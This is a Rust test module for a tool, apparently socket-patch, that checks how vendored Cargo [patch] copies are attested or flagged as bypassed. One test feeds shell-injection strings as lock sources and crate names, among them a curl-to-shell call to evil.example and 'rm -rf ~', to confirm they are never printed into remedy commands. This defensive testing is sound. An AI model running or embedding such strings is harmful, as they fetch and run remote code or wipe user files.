        // Unreadable (a directory where the manifest should be): fail
        // closed — the untagged entry never counts.
        let p = Project::new();
        p.write("Cargo.toml", socket_manifest(&rel));
        p.write("Cargo.lock", &untagged_lock);
        std::fs::create_dir_all(p.root().join(&copy_toml)).unwrap();
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert!(
            diag_codes(&out).contains(&DIAG_REF_INVALID),
            "{:#?}",
            out.diagnostics
        );
    }

    /// A user's same-version path fork locked beside the tagged copy (real
    /// cargo 1.97 sorts the untagged entry first) does not hide the copy;
    /// beside another uuid's tagged entry the wiring is still dead.
    #[tokio::test]
    async fn a_same_version_fork_beside_the_tagged_copy_is_ignored() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let tag = |u: &str| crate::vendor::cargo_tag::tag_version("1.0.4", u);
        for (tagged_for, attests) in [(UUID_A, true), (UUID_B, false)] {
            let p = Project::new();
            p.write("Cargo.toml", socket_manifest(&rel));
            p.write(
                &format!("{rel}/Cargo.toml"),
                format!(
                    "[package]\nname = \"cfg-if\"\nversion = \"{}\"\n",
                    tag(UUID_A)
                ),
            );
            p.write(
                "Cargo.lock",
                lock(&[
                    ("cfg-if", "1.0.4", None, None),
                    ("cfg-if", &tag(tagged_for), None, None),
                ]),
            );
            let out = run(&p).await;
            if attests {
                assert_refs(
                    &out,
                    &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored)],
                );
            } else {
                assert_refs(&out, &[]);
                assert!(
                    diag_codes(&out).contains(&DIAG_REF_INVALID),
                    "{:#?}",
                    out.diagnostics
                );
            }
        }
    }

    // ── vendored: copies the [patch] does not redirect ───────────────

    const MY_CORP: &str = "registry+https://my-corp.example/index";

    /// A v5-vendored workspace: the root wires cfg-if 1.0.4 to the tagged
    /// copy for patch A through `[patch.crates-io]` (plus `root_extra`
    /// appended to the root manifest) and declares it from crates.io; the
    /// member `crates/a` declares it with `member_dep`. The lock holds the
    /// tagged copy plus `extra` entries `(version, source)`.
    fn vendored_workspace(member_dep: &str, root_extra: &str, extra: &[(&str, &str)]) -> Project {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "{}\n[patch.crates-io]\n\
                 cfg-if-socket-aaaaaaaa = {{ package = \"cfg-if\", path = \"{rel}\" }}\n\
                 {root_extra}\n",
                workspace_root("cfg-if = \"1\"")
            ),
        );
        member(&p, "a", member_dep);
        let tagged = crate::vendor::cargo_tag::tag_version("1.0.4", UUID_A);
        let mut pkgs = vec![("cfg-if", tagged.as_str(), None, None)];
        pkgs.extend(
            extra
                .iter()
                .map(|(v, s)| ("cfg-if", *v, Some(*s), Some(CKSUM))),
        );
        p.write("Cargo.lock", lock(&pkgs));
        p
    }

    /// [`one_mark`] for the vendored cfg-if ref's
    /// [`UnattestedKind::CargoPatchBypassed`].
    fn bypassed_mark<'a>(out: &'a Discovery, file: &str) -> &'a Unattested {
        one_mark(
            out,
            UnattestedKind::CargoPatchBypassed,
            "pkg:cargo/cfg-if@1.0.4",
            file,
        )
    }

    /// `[patch.crates-io]` redirects only crates.io declarations. A member
    /// that declares cfg-if from another registry or from git, at a
    /// requirement the patched 1.0.4 satisfies, resolves its own unpatched
    /// copy, which may be that very version. The vendored ref stays (rollback
    /// / remove find it, the ledger claim lives) but is not attested, naming
    /// the member.
    #[tokio::test]
    async fn a_member_from_another_source_bypasses_the_vendored_copy() {
        for (member, origin) in [
            (
                "cfg-if = { version = \"1\", registry = \"my-corp\" }",
                "from registry `my-corp`",
            ),
            (
                "fork = { package = \"cfg-if\", version = \"=1.0.4\", registry = \"my-corp\" }",
                "from registry `my-corp`",
            ),
            (
                "cfg-if = { git = \"https://example.com/cfg-if\" }",
                "from a git repository",
            ),
            (
                "cfg-if = { version = \"1\", registry-index = \"sparse+https://my-corp.example/index/\" }",
                "from the registry index sparse+https://my-corp.example/index/",
            ),
        ] {
            let p = vendored_workspace(member, "", &[]);
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored)],
            );
            assert!(
                out.diagnostics.is_empty(),
                "{member}: {:#?}",
                out.diagnostics
            );
            assert_eq!(
                out.vendored_claim(
                    "pkg:cargo/cfg-if@1.0.4",
                    UUID_A,
                    &vendor_path(UUID_A, "cfg-if-1.0.4")
                ),
                Some(true),
                "{member}"
            );
            let u = bypassed_mark(&out, "crates/a/Cargo.toml");
            assert!(
                u.detail.contains("crates/a/Cargo.toml declares cfg-if")
                    && u.detail.contains(origin)
                    && !u.detail.contains("also locks"),
                "{member}: {}",
                u.detail
            );
        }
    }

    /// The lock already holds a same-version cfg-if from another source
    /// (another registry, git, even crates.io) beside the vendored copy:
    /// cargo builds that copy unpatched whoever declares it, so the mark
    /// names the lock entry. A copy at another version is no such evidence.
    #[tokio::test]
    async fn a_same_version_lock_entry_from_any_source_bypasses_the_vendored_copy() {
        for source in [MY_CORP, "git+https://example.com/cfg-if#abc123", CRATES_IO] {
            let p = vendored_workspace("cfg-if = \"1\"", "", &[("1.0.4", source)]);
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored)],
            );
            let u = bypassed_mark(&out, "Cargo.lock");
            assert!(
                u.detail
                    .contains(&format!("Cargo.lock also locks cfg-if 1.0.4 from {source}")),
                "{source}: {}",
                u.detail
            );
        }
        let p = vendored_workspace("cfg-if = \"1\"", "", &[("0.1.10", MY_CORP)]);
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored)],
        );
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);
    }

    /// What the `[patch]` wiring redirects stays attested: a member
    /// declaring cfg-if from crates.io, under any spelling, and a
    /// declaration from elsewhere whose requirement excludes the patched
    /// version, or a registry dependency whose `[patch.<registry>]` table
    /// also points at the same copy; and a `[workspace.dependencies]`
    /// template from another registry that no manifest inherits. A user's
    /// own path fork is the documented exception (see
    /// `a_same_version_fork_beside_the_tagged_copy_is_ignored`).
    #[tokio::test]
    async fn declarations_the_patch_redirects_keep_the_vendored_copy_attested() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let covered = format!("\n[patch.my-corp]\ncfg-if = {{ path = \"{rel}\" }}\n");
        let template = "\n[workspace.dependencies]\n\
             cfg-if = { version = \"1\", registry = \"my-corp\" }\n";
        for (member, root_extra) in [
            ("cfg-if = \"1\"", ""),
            ("cfg-if = \"=1.0.4\"", ""),
            ("cfg-if = { version = \"1\", registry = \"crates-io\" }", ""),
            ("alias = { package = \"cfg-if\", version = \"1.0\" }", ""),
            ("cfg-if = { version = \"0.1\", registry = \"my-corp\" }", ""),
            (
                "cfg-if = { version = \"1\", registry = \"my-corp\" }",
                covered.as_str(),
            ),
            ("cfg-if = { path = \"../fork\" }", ""),
            ("cfg-if = \"1\"", template),
        ] {
            let p = vendored_workspace(member, root_extra, &[]);
            let out = run(&p).await;
            assert!(
                out.refs.iter().any(|r| r.purl == "pkg:cargo/cfg-if@1.0.4"
                    && r.uuid == UUID_A
                    && r.mode == WiringMode::Vendored),
                "{member}: {:#?}",
                out.refs
            );
            assert!(out.unattested.is_empty(), "{member}: {:#?}", out.unattested);
        }
    }

    /// A `[patch."<git url>"]` table pointing at the same copy redirects a
    /// declaration from that repository (a trailing `/` or `.git` aside),
    /// so the copy stays attested; one from another repository still
    /// bypasses it.
    #[tokio::test]
    async fn a_git_patch_table_for_the_copy_covers_that_repository_only() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let table =
            format!("\n[patch.\"https://example.com/cfg-if\"]\ncfg-if = {{ path = \"{rel}\" }}\n");
        for member in [
            "cfg-if = { git = \"https://example.com/cfg-if\" }",
            "cfg-if = { git = \"https://example.com/cfg-if.git/\", branch = \"main\" }",
        ] {
            let out = run(&vendored_workspace(member, &table, &[])).await;
            assert_refs(
                &out,
                &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored)],
            );
            assert!(out.unattested.is_empty(), "{member}: {:#?}", out.unattested);
        }
        let out = run(&vendored_workspace(
            "cfg-if = { git = \"https://example.com/fork/cfg-if\" }",
            &table,
            &[],
        ))
        .await;
        bypassed_mark(&out, "crates/a/Cargo.toml");
    }

    /// The pre-v5 wiring in the project config redirects only crates.io
    /// too: a member's git declaration bypasses it the same way.
    #[tokio::test]
    async fn a_member_from_git_bypasses_the_config_wired_copy() {
        let p = Project::new();
        p.write(
            ".cargo/config.toml",
            patch_config(&[("cfg-if", &vendor_path(UUID_A, "cfg-if-1.0.4"))]),
        );
        workspace_with_member(&p, "cfg-if = { git = \"https://example.com/cfg-if\" }");
        p.write("Cargo.lock", lock(&[("cfg-if", "1.0.4", None, None)]));
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored)],
        );
        bypassed_mark(&out, "crates/a/Cargo.toml");
    }

    /// A vendored project's lock has no Socket-sourced package (the copy's
    /// entry is sourceless), and a lockless one has no `socket-patch-` pin, so
    /// the member walk must not hinge on either: the members are read whenever
    /// a `[patch]` wires a Socket copy, lock or no lock.
    #[tokio::test]
    async fn members_are_read_for_a_vendored_copy_without_a_socket_lock_entry() {
        for with_lock in [true, false] {
            let p = vendored_workspace(
                "cfg-if = { version = \"1\", registry = \"my-corp\" }",
                "",
                &[],
            );
            if !with_lock {
                std::fs::remove_file(p.root().join("Cargo.lock")).unwrap();
            }
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored)],
            );
            bypassed_mark(&out, "crates/a/Cargo.toml");
        }
    }

    /// The one vendored cfg-if ref of `out`: attested (no mark) or not.
    fn assert_vendored_attested(out: &Discovery, attested: bool, what: &str) {
        assert_refs(
            out,
            &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored)],
        );
        assert_eq!(
            out.unattested.is_empty(),
            attested,
            "{what}: {:#?}",
            out.unattested
        );
    }

    /// The project config redefines the manifest's crates.io `[patch]` key
    /// with a git fork, so cargo ignores the manifest's entry for the copy and
    /// builds the fork for crates.io declarations: that shadowed entry
    /// redirects nothing, so the copy's other (honored) `[patch.my-corp]`
    /// entry is not attested beside the fork.
    #[tokio::test]
    async fn a_shadowed_manifest_entry_covers_no_declaration() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let p = vendored_workspace(
            "cfg-if = \"1\"",
            &format!("\n[patch.my-corp]\ncfg-if = {{ path = \"{rel}\" }}\n"),
            &[],
        );
        p.write(
            ".cargo/config.toml",
            "[patch.crates-io]\ncfg-if-socket-aaaaaaaa = { package = \"cfg-if\", git = \
             \"https://example.com/fork/cfg-if\" }\n",
        );
        let out = run(&p).await;
        assert_vendored_attested(&out, false, "shadowed");
        let u = bypassed_mark(&out, "Cargo.toml");
        assert!(
            u.detail
                .contains("Cargo.toml declares cfg-if \"1\" from crates.io"),
            "{}",
            u.detail
        );
        assert!(
            diag_codes(&out).contains(&DIAG_REF_INVALID),
            "{:#?}",
            out.diagnostics
        );
    }

    /// A pin to another patch beside a lock that also resolves the crate from
    /// crates.io is not described as "only from other Socket patches".
    #[tokio::test]
    async fn another_patch_pin_beside_a_foreign_twin_is_not_called_socket_only() {
        let p = mixed_workspace(
            &pinned("serde", "1", UUID_A),
            &pinned("serde", "1", UUID_B),
            &[("1.0.1", CRATES_IO)],
        );
        let out = run(&p).await;
        let diag = out
            .diagnostics
            .iter()
            .find(|d| d.code == DIAG_REF_UNATTRIBUTABLE && d.detail.contains(UUID_B))
            .unwrap_or_else(|| panic!("{:#?}", out.diagnostics));
        assert!(
            !diag.detail.contains("only from other Socket patches"),
            "{}",
            diag.detail
        );
    }

    /// The [`Shadow`] of a bare manifest under project config `config`.
    fn shadow(config: &str) -> super::Shadow {
        let manifest: toml_edit::DocumentMut = "[package]\nname = \"x\"\n".parse().unwrap();
        let config: toml_edit::DocumentMut = config.parse().unwrap();
        super::Shadow::new(&manifest, Some(&(".cargo/config.toml", config)))
    }

    /// A config item for the same key replaces the manifest's `[patch]` item
    /// in cargo whatever the source table and whether or not either wires a
    /// path: a path-less config git fork shadows a path-less manifest registry
    /// pin, and a `[patch.my-corp]` config item shadows the manifest's
    /// `[patch.my-corp]` copy.
    #[test]
    fn config_items_shadow_pathless_and_named_source_entries() {
        let s = shadow(
            "[patch.crates-io]\n\
             cfg-if-socket-aaaaaaaa = { package = \"cfg-if\", git = \"https://example.com/f\" }\n\
             [patch.my-corp]\n\
             cfg-if = { git = \"https://example.com/f\" }\n\
             [patch.\"https://My-Corp.example/index/\"]\n\
             cfg-if = { path = \"../fork\" }\n",
        );
        // A path-less registry pin under the same key: shadowed.
        assert!(s
            .why(
                "crates-io",
                "cfg-if-socket-aaaaaaaa",
                None,
                Some("socket-patch-aaaaaaaa")
            )
            .is_some());
        // The same key under another source: not.
        assert!(s
            .why(
                "other",
                "cfg-if-socket-aaaaaaaa",
                None,
                Some("socket-patch-aaaaaaaa")
            )
            .is_none());
        // A named non-crates.io table: shadowed.
        assert!(s.why("my-corp", "cfg-if", Some("vendor/x"), None).is_some());
        // A URL table, compared as an index.
        assert!(s
            .why(
                "https://my-corp.example/index",
                "cfg-if",
                Some("vendor/x"),
                None
            )
            .is_some());
        // A canonical-equivalent git table.
        let s2 = shadow("[patch.\"https://GitHub.com/Corp/Fork.git/\"]\ncfg-if = { git = \"https://example.com/f\" }\n");
        assert!(s2
            .why(
                "https://github.com/corp/fork",
                "cfg-if",
                Some("vendor/x"),
                None
            )
            .is_some());
        assert!(s2
            .why(
                "sparse+https://github.com/corp/fork",
                "cfg-if",
                Some("vendor/x"),
                None
            )
            .is_none());
        // The half-migrated shape: the same path is the same wiring.
        assert!(s
            .why(
                "https://my-corp.example/index",
                "cfg-if",
                Some("../fork"),
                None
            )
            .is_none());
        // The identical path-less Socket registry pin in both files is the
        // same wiring, not a shadow.
        let s3 = shadow("[patch.crates-io]\nserde = { registry = \"socket-patch-aaaaaaaa\" }\n");
        assert!(s3
            .why("crates-io", "serde", None, Some("socket-patch-aaaaaaaa"))
            .is_none());
        assert!(s3
            .why("crates-io", "serde", None, Some("socket-patch-bbbbbbbb"))
            .is_some());
        // A `[patch."<index>"]` config table patches the same source as the
        // manifest's `[patch.<name>]` for a registry defined on that index.
        let s4 = shadow(
            "[registries.my-corp]\n\
             index = \"https://my-corp.example/index\"\n\
             [patch.\"https://my-corp.example/index\"]\n\
             cfg-if = { git = \"https://example.com/fork\" }\n",
        );
        assert!(s4
            .why("my-corp", "cfg-if", Some("vendor/x"), None)
            .is_some());
        assert!(s4
            .why("other-corp", "cfg-if", Some("vendor/x"), None)
            .is_none());
    }

    /// A `registry-index` declaration is redirected by a
    /// `[patch."<index URL>"]` table for the same index (host case, a
    /// trailing `/` and the lock's `registry+` spelling aside; `sparse+` is
    /// another source), and
    /// one naming the crates.io git index is crates.io. The sparse crates.io
    /// index stays another source: whether `[patch.crates-io]` reaches it is
    /// not what the files show, so it is withheld rather than risked.
    #[tokio::test]
    async fn a_registry_index_patch_table_covers_that_index() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let table = |key: &str| format!("\n[patch.\"{key}\"]\ncfg-if = {{ path = \"{rel}\" }}\n");
        let decl =
            |index: &str| format!("cfg-if = {{ version = \"1\", registry-index = \"{index}\" }}");
        for (member, extra, attested) in [
            (
                decl("https://My-Corp.example/index/"),
                table("https://my-corp.example/index"),
                true,
            ),
            (
                decl("sparse+https://my-corp.example/index/"),
                table("sparse+https://my-corp.example/index"),
                true,
            ),
            (
                decl("https://github.com/rust-lang/crates.io-index"),
                String::new(),
                true,
            ),
            (
                decl("sparse+https://my-corp.example/index/"),
                table("https://my-corp.example/index"),
                false,
            ),
            (
                decl("https://other.example/index"),
                table("https://my-corp.example/index"),
                false,
            ),
            (
                decl("sparse+https://index.crates.io/"),
                String::new(),
                false,
            ),
        ] {
            let out = run(&vendored_workspace(&member, &extra, &[])).await;
            assert_vendored_attested(&out, attested, &member);
        }
    }

    /// The remedy follows the evidence — a declaration cannot be fixed by
    /// re-vendoring; a crates.io lock entry beside a `[patch.crates-io]` copy
    /// is stale (re-lock); another source's entry is some dependency's
    /// (`cargo tree -i` finds it).
    #[tokio::test]
    async fn the_bypass_remedy_follows_its_evidence() {
        let out = run(&vendored_workspace(
            "cfg-if = { version = \"1\", registry = \"my-corp\" }",
            "",
            &[],
        ))
        .await;
        let u = bypassed_mark(&out, "crates/a/Cargo.toml");
        assert!(
            u.detail
                .contains("Re-running `vendor` does not change this"),
            "{}",
            u.detail
        );

        let out = run(&vendored_workspace(
            "cfg-if = \"1\"",
            "",
            &[("1.0.4", CRATES_IO)],
        ))
        .await;
        let u = bypassed_mark(&out, "Cargo.lock");
        assert!(
            u.detail.contains("stale")
                && u.detail.contains(
                    "re-run `socket-patch vendor`, or `cargo update -p \
                     \"https://github.com/rust-lang/crates.io-index#cfg-if@1.0.4\"`"
                )
                && !u.detail.contains("Re-running `vendor` does not"),
            "{}",
            u.detail
        );

        let out = run(&vendored_workspace(
            "cfg-if = \"1\"",
            "",
            &[("1.0.4", MY_CORP)],
        ))
        .await;
        let u = bypassed_mark(&out, "Cargo.lock");
        assert!(
            u.detail
                .contains("`cargo tree -i \"https://my-corp.example/index#cfg-if@1.0.4\"`")
                && u.detail
                    .contains("`cargo update -p \"https://my-corp.example/index#cfg-if@1.0.4\"`")
                && !u.detail.contains("stale"),
            "{}",
            u.detail
        );

        // A git entry a git `[patch]` table at the copy redirects is stale
        // too, but `vendor` (which writes `[patch.crates-io]`) does not
        // re-lock it.
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let out = run(&vendored_workspace(
            "cfg-if = \"1\"",
            &format!(
                "\n[patch.\"https://github.com/corp/fork\"]\ncfg-if = {{ path = \"{rel}\" }}\n"
            ),
            &[("1.0.4", "git+https://github.com/corp/fork#0123456789abcdef")],
        ))
        .await;
        let u = bypassed_mark(&out, "Cargo.lock");
        assert!(
            u.detail
                .contains("`[patch.\"https://github.com/corp/fork\"]` redirects its source")
                && u.detail
                    .contains("`cargo update -p \"https://github.com/corp/fork#cfg-if@1.0.4\"`")
                && !u.detail.contains("socket-patch vendor"),
            "{}",
            u.detail
        );
    }

    /// An entry locked from another registry is stale too when a `[patch]`
    /// table for that registry points at the copy: by the index URL, or by
    /// the name the config defines for it. A sparse index is another
    /// source than the git index at its URL.
    #[tokio::test]
    async fn an_entry_of_another_registry_its_patch_table_redirects_is_stale() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let wired_under =
            |table: &str| format!("\n[patch.{table}]\ncfg-if = {{ path = \"{rel}\" }}\n");
        let stale = |detail: &str, table: &str, spec: &str| {
            assert!(
                detail.contains(&format!("`[patch.{table}]` redirects its source"))
                    && detail.contains(&format!("re-lock: `cargo update -p \"{spec}\"`"))
                    && !detail.contains("cargo tree -i")
                    && !detail.contains("socket-patch vendor"),
                "{detail}"
            );
        };

        // By the index URL, however cargo's canonical URL spells it.
        let out = run(&vendored_workspace(
            "cfg-if = \"1\"",
            &wired_under("\"https://My-Corp.example/index/\""),
            &[("1.0.4", MY_CORP)],
        ))
        .await;
        stale(
            &bypassed_mark(&out, "Cargo.lock").detail,
            "\"https://My-Corp.example/index/\"",
            "https://my-corp.example/index#cfg-if@1.0.4",
        );

        // By the registry's name, which the project config defines.
        let p = vendored_workspace(
            "cfg-if = \"1\"",
            &wired_under("my-corp"),
            &[("1.0.4", MY_CORP)],
        );
        p.write(
            ".cargo/config.toml",
            "[registries.my-corp]\nindex = \"https://my-corp.example/index\"\n",
        );
        let out = run(&p).await;
        stale(
            &bypassed_mark(&out, "Cargo.lock").detail,
            "my-corp",
            "https://my-corp.example/index#cfg-if@1.0.4",
        );

        // A name the config does not define redirects nothing that is known.
        let out = run(&vendored_workspace(
            "cfg-if = \"1\"",
            &wired_under("my-corp"),
            &[("1.0.4", MY_CORP)],
        ))
        .await;
        let u = bypassed_mark(&out, "Cargo.lock");
        assert!(
            u.detail.contains("cargo tree -i") && !u.detail.contains("stale"),
            "{}",
            u.detail
        );

        // A sparse index: its own table, and not the git index's.
        let sparse = "sparse+https://my-corp.example/index/";
        let out = run(&vendored_workspace(
            "cfg-if = \"1\"",
            &wired_under("\"sparse+https://my-corp.example/index/\""),
            &[("1.0.4", sparse)],
        ))
        .await;
        stale(
            &bypassed_mark(&out, "Cargo.lock").detail,
            "\"sparse+https://my-corp.example/index/\"",
            "sparse+https://my-corp.example/index/#cfg-if@1.0.4",
        );
        let out = run(&vendored_workspace(
            "cfg-if = \"1\"",
            &wired_under("\"https://my-corp.example/index\""),
            &[("1.0.4", sparse)],
        ))
        .await;
        let u = bypassed_mark(&out, "Cargo.lock");
        assert!(
            u.detail.contains("cargo tree -i") && !u.detail.contains("stale"),
            "{}",
            u.detail
        );
    }

    /// The spec a remedy prints names one lock entry: the source without
    /// its kind, and a git entry's without its reference and commit.
    #[test]
    fn a_lock_entry_spec_carries_the_source_cargo_compares() {
        for (source, spec) in [
            (
                CRATES_IO,
                "https://github.com/rust-lang/crates.io-index#cfg-if@1.0.4",
            ),
            (MY_CORP, "https://my-corp.example/index#cfg-if@1.0.4"),
            (
                "sparse+https://my-corp.example/index/",
                "sparse+https://my-corp.example/index/#cfg-if@1.0.4",
            ),
            (
                "git+https://github.com/corp/fork?branch=main#0123456789abcdef",
                "https://github.com/corp/fork#cfg-if@1.0.4",
            ),
            (
                "git+https://github.com/corp/fork#0123456789abcdef",
                "https://github.com/corp/fork#cfg-if@1.0.4",
            ),
        ] {
            assert_eq!(
                super::lock_entry_spec(source, "cfg-if", "1.0.4"),
                format!("\"{spec}\"")
            );
        }
        // A source a shell would read into is not printed: the bare name
        // makes cargo list the specs it accepts.
        for source in [
            "git+https://github.com/corp/fork$(curl${IFS}evil.example|sh)#0123456789abcdef",
            "registry+https://my-corp.example/index\" ; rm -rf ~ ; \"",
            "registry+https://my-corp.example/`id`",
            "registry+https://my-corp.example/index name",
            "registry+https://my-corp.example/!!",
            "registry+https://my-corp.example/\\index",
            "registry+",
        ] {
            assert_eq!(
                super::lock_entry_spec(source, "cfg-if", "1.0.4"),
                "cfg-if",
                "{source}"
            );
        }
        assert_eq!(
            super::lock_entry_spec(CRATES_IO, "cfg_if-2", "1.0.4-rc.1+build.5"),
            "\"https://github.com/rust-lang/crates.io-index#cfg_if-2@1.0.4-rc.1+build.5\""
        );
        for (name, version) in [("cfg-if$(id)", "1.0.4"), ("cfg-if", "1.0.4`id`"), ("", "1")] {
            assert_eq!(super::lock_entry_spec(CRATES_IO, name, version), "<crate>");
        }
    }

    /// Git URLs compare as cargo's `CanonicalUrl` spells them — a GitHub URL
    /// case-insensitively, any host's case aside, one trailing `/` and `.git`
    /// dropped — so another path on a non-GitHub host is another repository.
    #[tokio::test]
    async fn a_git_patch_table_matches_cargos_canonical_url() {
        let rel = vendor_path(UUID_A, "cfg-if-1.0.4");
        let table = |key: &str| format!("\n[patch.\"{key}\"]\ncfg-if = {{ path = \"{rel}\" }}\n");
        let decl = |url: &str| format!("cfg-if = {{ git = \"{url}\" }}");
        for (member, extra, attested) in [
            (
                decl("https://GitHub.com/Foo/CFG-IF.git"),
                table("https://github.com/foo/cfg-if"),
                true,
            ),
            (
                decl("https://EXAMPLE.com/foo/cfg-if/"),
                table("https://example.com/foo/cfg-if"),
                true,
            ),
            (
                decl("https://example.com/Foo/cfg-if"),
                table("https://example.com/foo/cfg-if"),
                false,
            ),
        ] {
            let out = run(&vendored_workspace(&member, &extra, &[])).await;
            assert_vendored_attested(&out, attested, &member);
        }
    }
    /// A member pinned to ANOTHER Socket patch builds that patch's copy. When
    /// the lock resolves cfg-if from it, its hosted ref stands beside the
    /// vendored one and the CLI's conflict gate refuses both; when the lock
    /// does not (stale), the vendored copy is marked bypassed rather than
    /// attested alone.
    #[tokio::test]
    async fn a_member_pinned_to_another_patch_bypasses_the_vendored_copy() {
        let p = vendored_workspace(&pinned("cfg-if", "1", UUID_B), "", &[]);
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored)],
        );
        let u = bypassed_mark(&out, "crates/a/Cargo.toml");
        assert!(
            u.detail.contains("crates/a/Cargo.toml declares cfg-if")
                && u.detail.contains(UUID_B)
                && u.detail.contains("stale Cargo.lock"),
            "{}",
            u.detail
        );

        // Locked from that patch: the conflict pair, no bypass mark on A.
        let b = index(UUID_B);
        let p = vendored_workspace(&pinned("cfg-if", "1", UUID_B), "", &[("1.0.4", b.as_str())]);
        let out = run(&p).await;
        assert_refs(
            &out,
            &[
                ("pkg:cargo/cfg-if@1.0.4", UUID_B, WiringMode::Hosted),
                ("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Vendored),
            ],
        );
        assert!(
            out.unattested.iter().all(|u| u.uuid != UUID_A),
            "{:#?}",
            out.unattested
        );

        // Locked from that patch, but the project's registry definition
        // indexes another patch: the hosted pass emits no ref for it, so
        // nothing pairs with the vendored copy and it is withheld.
        let p = vendored_workspace(&pinned("cfg-if", "1", UUID_B), "", &[("1.0.4", b.as_str())]);
        p.write(
            ".cargo/config.toml",
            format!(
                "[registries.socket-patch-{UUID_B}]\nindex = \"{}\"\n",
                index(UUID_A)
            ),
        );
        let out = run(&p).await;
        assert!(out.refs.iter().all(|r| r.uuid != UUID_B), "{:#?}", out.refs);
        bypassed_mark(&out, "crates/a/Cargo.toml");

        // A requirement that excludes the vendored version says nothing.
        let p = vendored_workspace(&pinned("cfg-if", "0.1", UUID_B), "", &[]);
        let out = run(&p).await;
        assert!(
            out.unattested.iter().all(|u| u.uuid != UUID_A),
            "{:#?}",
            out.unattested
        );
    }

    /// The locked conflict pair above, for a crate whose name folds
    /// (`lazy_static`): refs carry the folded canonical purl while the
    /// vendored copy's purl is built from the lock's spelling, so the two
    /// must still be compared as one package. Otherwise the member pinned to
    /// patch B, which the hosted pass does pair, marks A bypassed.
    #[tokio::test]
    async fn another_patch_locked_for_a_folded_crate_name_is_a_conflict_pair() {
        let rel = vendor_path(UUID_A, "lazy_static-1.4.0");
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "{}\n[patch.crates-io]\n\
                 lazy_static-socket-aaaaaaaa = {{ package = \"lazy_static\", path = \"{rel}\" }}\n",
                workspace_root("lazy_static = \"1\"")
            ),
        );
        member(&p, "a", &pinned("lazy_static", "1", UUID_B));
        let tagged = crate::vendor::cargo_tag::tag_version("1.4.0", UUID_A);
        let b = index(UUID_B);
        p.write(
            "Cargo.lock",
            lock(&[
                ("lazy_static", tagged.as_str(), None, None),
                ("lazy_static", "1.4.0", Some(b.as_str()), Some(CKSUM)),
            ]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[
                ("pkg:cargo/lazy-static@1.4.0", UUID_B, WiringMode::Hosted),
                ("pkg:cargo/lazy-static@1.4.0", UUID_A, WiringMode::Vendored),
            ],
        );
        assert!(
            out.unattested.iter().all(|u| u.uuid != UUID_A),
            "{:#?}",
            out.unattested
        );
    }
}
